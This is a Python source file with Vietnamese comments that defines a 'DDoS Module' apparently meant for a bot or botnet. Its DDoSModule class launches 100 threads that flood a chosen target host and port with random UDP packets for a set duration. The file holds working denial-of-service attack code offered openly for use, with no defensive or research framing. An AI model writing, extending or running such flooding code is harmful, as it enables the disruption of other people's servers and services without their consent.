#!/usr/bin/env python3
"""
DDoS Module
Module tấn công DDoS cho bot
"""

import socket
import threading
import time
import random
from typing import Dict, Optional  # ← Thêm dòng này

class DDoSModule:
    """Module tấn công DDoS"""
    
    def __init__(self):
        self.running = False
        self.threads = []
        self.target = None
        self.port = 80
        self.duration = 30
    
    def start(self, target: str, port: int = 80, duration: int = 30) -> Dict:  # ← Giữ nguyên
        """Start DDoS attack"""
        if self.running:
            return {"error": "Attack already running"}
        
        self.target = target
        self.port = port
        self.duration = duration
        self.running = True
        
        # Start attack threads
        num_threads = 100
        for i in range(num_threads):
            t = threading.Thread(target=self._attack_worker)
            t.daemon = True
            t.start()
            self.threads.append(t)
        
        # Schedule stop
        threading.Timer(duration, self.stop).start()
        
        return {
            "success": True,
            "target": target,
            "port": port,
            "duration": duration,
            "threads": num_threads
        }
    
    def stop(self) -> Dict:  # ← Giữ nguyên
        """Stop DDoS attack"""
        self.running = False
        
        # Wait for threads
        for t in self.threads:
            t.join(timeout=1)
        self.threads.clear()
        
        return {"success": True, "message": "Attack stopped"}
    
    def _attack_worker(self):
        """Worker thread for attack"""
        while self.running:
            try:
                # Create socket
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(1)
                
                # Random data
                data = random._urandom(1024)
                
                # Send packet
                sock.sendto(data, (self.target, self.port))
                sock.close()
                
                # Random delay
                time.sleep(random.uniform(0.001, 0.01))
                
            except:
                pass